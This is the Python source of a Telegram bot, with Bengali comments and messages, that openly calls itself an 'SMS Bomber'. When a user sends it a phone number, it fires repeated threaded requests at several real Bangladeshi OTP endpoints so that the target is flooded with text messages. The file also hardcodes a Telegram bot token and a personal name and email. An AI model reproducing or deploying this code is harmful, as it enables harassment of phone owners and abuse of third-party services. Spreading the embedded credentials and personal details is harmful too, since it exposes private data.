import telebot
import requests
import threading
import time
import os

# আপনার দেওয়া টোকেন সরাসরি বসানো হয়েছে
API_TOKEN = '8090645130:AAHQS4bgXuBwSJL6MSDjuzBv7p6Xir314w4'
bot = telebot.TeleBot(API_TOKEN)

def send_bombing(phone):
    pure_number = phone[-11:]
    phone_no_88 = "88" + pure_number
    plus_88 = "+88" + pure_number

    api_list = [
        {"url": "https://cokestudio23.sslwireless.com/api/store-and-send-otp", "json": {"msisdn": phone_no_88, "name": "Aulad Hosen", "email": "uladhosenridoy@gmail.com", "dob": "2000-01-01", "occupation": "N/A", "gender": "male"}},
        {"url": "https://weblogin.grameenphone.com/backend/api/v1/otp", "json": {"msisdn": pure_number}},
        {"url": "https://apix.rabbitholebd.com/appv2/login/requestOTP", "json": {"mobile": plus_88}},
        {"url": "https://api.osudpotro.com/api/v1/users/send_otp", "json": {"mobile": plus_88, "deviceToken": "web", "language": "en", "os": "web"}},
        {"url": "https://fundesh.com.bd/api/auth/generateOTP?service_key=", "json": {"msisdn": pure_number}},
        {"url": "https://api.swap.com.bd/api/v1/send-otp", "json": {"phone": pure_number}},
        {"url": "https://api.bd.airtel.com/v1/account/login/otp", "json": {"phone_number": pure_number}}
    ]

    for api in api_list:
        try:
            requests.post(api["url"], json=api["json"], timeout=5)
        except:
            pass

@bot.message_handler(commands=['start'])
def start(message):
    bot.reply_to(message, "🔥 **SMS Bomber Bot Active!**\n\nনাম্বার বোম্বিং করতে লিখুন:\n`/bomb 01XXXXXXXXX`", parse_mode="Markdown")

@bot.message_handler(commands=['bomb'])
def bomb(message):
    args = message.text.split()
    if len(args) < 2:
        bot.reply_to(message, "❌ নাম্বার দেননি!")
        return
    
    target = args[1]
    bot.reply_to(message, f"🚀 **{target}** নাম্বারে বোম্বিং শুরু হয়েছে!")

    for _ in range(5):
        threading.Thread(target=send_bombing, args=(target,)).start()
        time.sleep(0.3)

    bot.send_message(message.chat.id, f"✅ {target} এ বোম্বিং শেষ!")

# Render এ রান করার জন্য পোলিং শুরু
print("বটটি এখন লাইভ আছে...")
bot.polling(none_stop=True)
